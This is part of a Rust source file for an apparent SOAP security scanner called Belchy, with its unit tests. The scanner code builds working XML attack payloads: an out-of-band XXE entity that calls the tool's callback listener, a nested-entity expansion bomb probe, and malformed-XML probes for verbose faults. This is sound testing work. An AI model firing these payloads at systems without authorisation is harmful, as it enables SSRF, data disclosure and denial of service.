        let (cb, tok) = eng.oob.plant("SOAP XXE", &base.endpoint, None, None).unwrap_or_default();
        if !tok.is_empty() {
            let subset = format!("<!ENTITY % bp SYSTEM \"http://{cb}/p\"> %bp;<!ENTITY bx SYSTEM \"http://{cb}/e\">");
            hold().await?;
            if let Some(resp) = send_doctype(eng, base, &subset, "&bx;", "XXE: out-of-band").await? {
                tokio::time::sleep(Duration::from_secs(3)).await;
                if !eng.oob.hits(&tok).is_empty() {
                    let d = "The XML parser fetched an external entity from Belchy's OOB listener: blind XXE / SSRF.";
                    push(mk("XXE: out-of-band", d.into(), "vulnerable", &resp), None);
                } else {
                    push(mk("XXE: out-of-band", "No callback within 3 s (late callbacks still appear in Issues).".into(), "ok", &resp), None);
                }
            }
        }
    }
    if opts.dos {
        let subset = "<!ENTITY a \"BELCHYAAAAAAAAAA\"><!ENTITY b \"&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;\"><!ENTITY c \"&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;\">";
        hold().await?;
        if let Some(resp) = send_doctype(eng, base, subset, "&c;", "entity expansion").await? {
            let n = body_text(&resp).matches("BELCHYAAAAAAAAAA").count();
            push(mk("Entity expansion (small bomb)", if n >= 100 { format!("Nested entities were expanded ({n} copies reflected): a larger billion-laughs payload would exhaust memory.") } else { "Not expanded / not reflected.".into() }, if n >= 100 { "vulnerable" } else { "ok" }, &resp), None);
        }
    }

    // ---- malformed XML / verbose faults
    {
        let mut r = base.clone();
        let x = crate::vault::expand(&base.xml);
        r.xml = format!("{}<unclosed>", x.trim_end().trim_end_matches('>'));
        r.auth.ws = WsSec::default();
        r.name = format!("{} (malformed XML)", base.name);
        let resp = run(r).await?;
        let t = body_text(&resp);
        if let Some(m) = stack.find(&t) {
            let d = format!("A malformed request produced a fault with internal details ({}).", m.as_str().chars().take(80).collect::<String>());
            report("Verbose SOAP fault (stack trace)", S::Low, &d, &resp);
            push(mk("Malformed XML", d, "suspicious", &resp), None);
        } else {
            push(mk("Malformed XML", "Rejected without internal details.".into(), "ok", &resp), None);
        }
    }

    // ---- WSDL exposure
    if let Some((target, path)) = http::parse_absolute(base.endpoint.trim()) {
        let p = path.split('?').next().unwrap_or("/");
        let authority = target.origin().split("://").nth(1).unwrap_or("").to_string();
        let text = format!("GET {p}?wsdl HTTP/1.1\r\nHost: {authority}\r\nUser-Agent: Belchy SOAP\r\n\r\n");
        let mut r = base.clone();
        r.auth = Auth::default();
        r.name = format!("{} (?wsdl)", base.name);
        hold().await?;
        let resp = send_text(eng, &target, &text, &r, "SOAP attack").await;
        if resp.status == 200 && body_text(&resp).contains("definitions") {
            push(mk("WSDL exposed", "The full service description is available without authentication at ?wsdl.".into(), "info", &resp), None);
        } else {
            push(mk("WSDL exposed", "Not published at ?wsdl.".into(), "ok", &resp), None);
        }
    }
    Ok(())
}

// =========================================================================== tests

#[cfg(test)]
mod tests {
    use super::*;

    pub const SAMPLE_WSDL: &str = r#"<?xml version="1.0" encoding="UTF-8"?>
<wsdl:definitions xmlns:wsdl="http://schemas.xmlsoap.org/wsdl/" xmlns:soap="http://schemas.xmlsoap.org/wsdl/soap/" xmlns:tns="http://www.soapui.org/sample/" xmlns:xsd="http://www.w3.org/2001/XMLSchema" name="SampleService" targetNamespace="http://www.soapui.org/sample/">
  <wsdl:types>
    <xsd:schema targetNamespace="http://www.soapui.org/sample/" elementFormDefault="unqualified">
      <xsd:complexType name="ItemType">
        <xsd:sequence>
          <xsd:element name="id" type="xsd:int"/>
          <xsd:element name="name" type="xsd:string"/>
          <xsd:element name="tags" type="xsd:string" minOccurs="0" maxOccurs="unbounded"/>
        </xsd:sequence>
        <xsd:attribute name="currency" type="xsd:string"/>
      </xsd:complexType>
      <xsd:complexType name="SpecialItem">
        <xsd:complexContent><xsd:extension base="tns:ItemType"><xsd:sequence><xsd:element name="discount" type="xsd:decimal" minOccurs="0"/></xsd:sequence></xsd:extension></xsd:complexContent>
      </xsd:complexType>
      <xsd:simpleType name="Status"><xsd:restriction base="xsd:string"><xsd:enumeration value="OPEN"/><xsd:enumeration value="CLOSED"/></xsd:restriction></xsd:simpleType>
      <xsd:element name="searchResponseContent">
        <xsd:complexType><xsd:sequence><xsd:element name="item" type="tns:SpecialItem" maxOccurs="unbounded"/><xsd:element name="status" type="tns:Status"/></xsd:sequence></xsd:complexType>
      </xsd:element>
      <xsd:element name="buyRequest">
        <xsd:complexType><xsd:sequence><xsd:element name="sessionid" type="xsd:string"/><xsd:choice><xsd:element name="itemId" type="xsd:int"/><xsd:element name="sku" type="xsd:string"/></xsd:choice></xsd:sequence></xsd:complexType>
      </xsd:element>
      <xsd:element name="buyResponse" type="xsd:string"/>
    </xsd:schema>
  </wsdl:types>
  <wsdl:message name="loginRequest"><wsdl:part name="username" type="xsd:string"/><wsdl:part name="password" type="xsd:string"/></wsdl:message>
  <wsdl:message name="loginResponse"><wsdl:part name="sessionid" type="xsd:string"/></wsdl:message>
  <wsdl:message name="searchRequest"><wsdl:part name="sessionid" type="xsd:string"/><wsdl:part name="searchstring" type="xsd:string"/></wsdl:message>
  <wsdl:message name="searchResponse"><wsdl:part name="searchresult" element="tns:searchResponseContent"/></wsdl:message>
  <wsdl:message name="buyMsg"><wsdl:part name="body" element="tns:buyRequest"/></wsdl:message>
  <wsdl:message name="buyResp"><wsdl:part name="body" element="tns:buyResponse"/></wsdl:message>
  <wsdl:portType name="SamplePort">
    <wsdl:operation name="login"><wsdl:documentation>Log in</wsdl:documentation><wsdl:input message="tns:loginRequest"/><wsdl:output message="tns:loginResponse"/></wsdl:operation>
    <wsdl:operation name="search"><wsdl:input message="tns:searchRequest"/><wsdl:output message="tns:searchResponse"/></wsdl:operation>
  </wsdl:portType>
  <wsdl:portType name="BuyPort">
    <wsdl:operation name="buy"><wsdl:input message="tns:buyMsg"/><wsdl:output message="tns:buyResp"/></wsdl:operation>
  </wsdl:portType>
  <wsdl:binding name="ServiceSoapBinding" type="tns:SamplePort">
    <soap:binding style="rpc" transport="http://schemas.xmlsoap.org/soap/http"/>
    <wsdl:operation name="login"><soap:operation soapAction="http://www.soapui.org/sample/login"/><wsdl:input><soap:body use="literal" namespace="http://www.soapui.org/sample/"/></wsdl:input><wsdl:output><soap:body use="literal" namespace="http://www.soapui.org/sample/"/></wsdl:output></wsdl:operation>
    <wsdl:operation name="search"><soap:operation soapAction="http://www.soapui.org/sample/search"/><wsdl:input><soap:body use="literal" namespace="http://www.soapui.org/sample/"/></wsdl:input><wsdl:output><soap:body use="literal" namespace="http://www.soapui.org/sample/"/></wsdl:output></wsdl:operation>
  </wsdl:binding>
  <wsdl:binding name="BuyBinding12" type="tns:BuyPort">
    <soap12:binding xmlns:soap12="http://schemas.xmlsoap.org/wsdl/soap12/" style="document" transport="http://schemas.xmlsoap.org/soap/http"/>
    <wsdl:operation name="buy"><soap12:operation xmlns:soap12="http://schemas.xmlsoap.org/wsdl/soap12/" soapAction="urn:buy"/><wsdl:input><soap12:body xmlns:soap12="http://schemas.xmlsoap.org/wsdl/soap12/" use="literal"/></wsdl:input><wsdl:output><soap12:body xmlns:soap12="http://schemas.xmlsoap.org/wsdl/soap12/" use="literal"/></wsdl:output></wsdl:operation>
  </wsdl:binding>
  <wsdl:service name="SampleService">
    <wsdl:port name="ServiceSoapPort" binding="tns:ServiceSoapBinding"><soap:address location="http://localhost:8088/mockServiceSoapBinding"/></wsdl:port>
    <wsdl:port name="BuyPort12" binding="tns:BuyBinding12"><soap12:address xmlns:soap12="http://schemas.xmlsoap.org/wsdl/soap12/" location="http://localhost:8088/buy"/></wsdl:port>
  </wsdl:service>
</wsdl:definitions>"#;

    #[test]
    fn wsdl_model_and_samples() {
        let d = build("sample.wsdl", &[("sample.wsdl".into(), SAMPLE_WSDL.into())], Vec::new()).unwrap();
        assert_eq!(d.name, "SampleService");
        assert_eq!(d.interfaces.len(), 2);
        let i = &d.interfaces[0];
        assert_eq!((i.name.as_str(), i.soap_version.as_str(), i.style.as_str()), ("ServiceSoapBinding", "1.1", "rpc"));
        assert_eq!(i.endpoints, vec!["http://localhost:8088/mockServiceSoapBinding"]);
        let login = &i.operations[0];
        assert_eq!((login.name.as_str(), login.soap_action.as_str(), login.doc.as_str()), ("login", "http://www.soapui.org/sample/login", "Log in"));
        assert!(login.request.contains("<sam:login>") && login.request.contains("<username>?</username>") && login.request.contains("xmlns:sam=\"http://www.soapui.org/sample/\""), "{}", login.request);
        xm::parse(&login.request).unwrap();
        let search = &i.operations[1];
        let resp = &search.response;
        // global element qualified, local unqualified, extension base content first, repetition comments, enumeration
        assert!(resp.contains("<sam:searchResponseContent>") && resp.contains("<!--1 or more repetitions:-->") && resp.contains("<item currency=\"?\">"), "{resp}");
        let id = resp.find("<id>").unwrap();
        assert!(id < resp.find("<discount>").unwrap(), "{resp}");
        assert!(resp.contains("<!--Zero or more repetitions:-->") && resp.contains("<!--one of: OPEN, CLOSED-->"), "{resp}");
        xm::parse(resp).unwrap();
        let b = &d.interfaces[1];
        assert_eq!((b.soap_version.as_str(), b.style.as_str(), b.endpoints[0].as_str()), ("1.2", "document", "http://localhost:8088/buy"));
        let buy = &b.operations[0].request;
        assert!(buy.contains("xmlns:soap=\"http://www.w3.org/2003/05/soap-envelope\"") && buy.contains("<!--You have a CHOICE of the next 2 items at this level-->") && buy.contains("<sam:buyRequest>"), "{buy}");
        assert!(d.components.complex_types.contains(&"ItemType".to_string()) && d.components.messages.len() == 6);
    }

    #[test]
    fn resolve_locations() {
        assert_eq!(resolve("https://h.test/a/b/svc?wsdl", "types.xsd"), "https://h.test/a/b/types.xsd");
        assert_eq!(resolve("https://h.test/a/b/svc?wsdl", "../x/t.xsd"), "https://h.test/a/x/t.xsd");
        assert_eq!(resolve("https://h.test/a/svc?wsdl", "/root.xsd"), "https://h.test/root.xsd");
        assert_eq!(resolve("https://h.test/a/svc", "?xsd=1"), "https://h.test/a/svc?xsd=1");
        assert_eq!(resolve("https://h.test/a/svc", "http://o.test/x.xsd"), "http://o.test/x.xsd");
        assert!(resolve("C:\\wsdl\\main.wsdl", "types.xsd").ends_with("types.xsd"));
    }

    #[test]
    fn digest_auth_rfc2617_example() {
        // RFC 2617 section 3.5
        let ch = r#"Digest realm="testrealm@host.com", qop="auth,auth-int", nonce="dcd98b7102dd2f0e8b11d0f600bfb0c093", opaque="5ccc069c403ebaf9f0171e9517f40e41""#;
        let h = digest_auth(ch, "Mufasa", "Circle Of Life", "GET", "/dir/index.html", "0a4f113b").unwrap();
        assert!(h.contains("response=\"6629fae49393a05397450978507c4ef1\""), "{h}");
        assert!(h.contains("opaque=\"5ccc069c403ebaf9f0171e9517f40e41\"") && h.contains("qop=auth"));
    }

    #[test]
    fn faults_and_probe_helpers() {
        let f = format!("<s:Envelope xmlns:s=\"{ENV11}\"><s:Body><s:Fault><faultcode>s:Client</faultcode><faultstring>Bad thing</faultstring></s:Fault></s:Body></s:Envelope>");
        assert_eq!(fault_of(&f).as_deref(), Some("Bad thing"));
        assert!(fault_of(&format!("<s:Envelope xmlns:s=\"{ENV11}\"><s:Body><x/></s:Body></s:Envelope>")).is_none());
        let env = format!("<?xml version=\"1.0\"?><s:Envelope xmlns:s=\"{ENV11}\"><s:Body><m:op xmlns:m=\"urn:m\"><a>1</a><b>2</b></m:op></s:Body></s:Envelope>");
        let x = with_doctype(&env, "<!ENTITY bx \"X\">", "&bx;").unwrap();
        assert!(x.starts_with("<?xml version=\"1.0\"?><!DOCTYPE s:Envelope [<!ENTITY bx \"X\">]>") && x.contains("]>\n<s:Envelope") || x.contains("]><s:Envelope"), "{x}");
        assert!(x.contains("<a>&bx;</a><b>2</b>"), "{x}");
    }

    /// A self-signed RSA test identity (generated with openssl for these tests only).
    fn test_signer() -> Option<Signer> {
        let dir = std::env::temp_dir().join(format!("belchy-soap-{}", rnd_hex(4)));
        std::fs::create_dir_all(&dir).ok()?;
        let key = dir.join("k.pem");
        let crt = dir.join("c.pem");
        let ok = std::process::Command::new("openssl")
            .args(["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", key.to_str()?, "-out", crt.to_str()?, "-days", "2", "-subj", "/CN=belchy-test"])
            .output()
            .ok()?
            .status
            .success();
        if !ok {
            return None;
        }
        let pem = format!("{}\n{}", std::fs::read_to_string(&crt).ok()?, std::fs::read_to_string(&key).ok()?);
        let _ = std::fs::remove_dir_all(&dir);
        Signer::from_pem(&pem).ok()
    }

    #[test]
    fn wssec_username_token_and_signature() {
        let env = format!("<soapenv:Envelope xmlns:soapenv=\"{ENV11}\" xmlns:sam=\"urn:sam\"><soapenv:Body><sam:login><username>bob</username></sam:login></soapenv:Body></soapenv:Envelope>");
        let ws = WsSec { username_token: true, username: "bob".into(), password: "pw".into(), password_type: "digest".into(), timestamp: true, ttl: 60, ..Default::default() };
        let out = apply_wssec(&env, &ws, None).unwrap();
        let doc = xm::parse(&out).unwrap();
        let sec = doc.find(&|e: &Element| e.ns == WSSE && e.local == "Security").unwrap();
        let ut = sec.child(WSSE, "UsernameToken").unwrap();
        let nonce = B64.decode(ut.child(WSSE, "Nonce").unwrap().text()).unwrap();
        let created = ut.child(WSU, "Created").unwrap().text();
        let mut h = sha1::Sha1::new();
        h.update(&nonce);
        h.update(created.as_bytes());
        h.update(b"pw");
        assert_eq!(ut.child(WSSE, "Password").unwrap().text(), B64.encode(h.finalize()));
        assert!(sec.child(WSU, "Timestamp").is_some());
        // header was created before the Body
        assert_eq!(doc.elements().map(|e| e.local.as_str()).collect::<Vec<_>>(), vec!["Header", "Body"]);

        let Some(signer) = test_signer() else { eprintln!("openssl not available: signature test skipped"); return };
        let ws = WsSec { timestamp: true, sign: true, sign_timestamp: true, ttl: 60, ..Default::default() };
        let out = apply_wssec(&env, &ws, Some(&signer)).unwrap();
        let doc = xm::parse(&out).unwrap();
        let sig = doc.find(&|e: &Element| e.ns == DS && e.local == "Signature").unwrap();
        let si = sig.child(DS, "SignedInfo").unwrap();
        // every reference digest matches the canonical form of its target
        let mut n = 0;
        for r in si.children_named(DS, "Reference") {
            let id = r.attr("URI").unwrap().trim_start_matches('#');
            let target = doc.find(&|e: &Element| e.attr_ns(WSU, "Id") == Some(id)).unwrap();
            assert_eq!(r.child(DS, "DigestValue").unwrap().text(), digest_b64(xm::exc_c14n(target).as_bytes(), false));
            n += 1;
        }
        assert_eq!(n, 2);
        // and the signature verifies with the certificate's public key
        let SignKey::Rsa(k) = &signer.key else { panic!() };
        let sigv = B64.decode(sig.child(DS, "SignatureValue").unwrap().text()).unwrap();
        let pk = ring::signature::UnparsedPublicKey::new(&ring::signature::RSA_PKCS1_2048_8192_SHA256, k.public().as_ref());
        pk.verify(xm::exc_c14n(si).as_bytes(), &sigv).unwrap();
    }
}
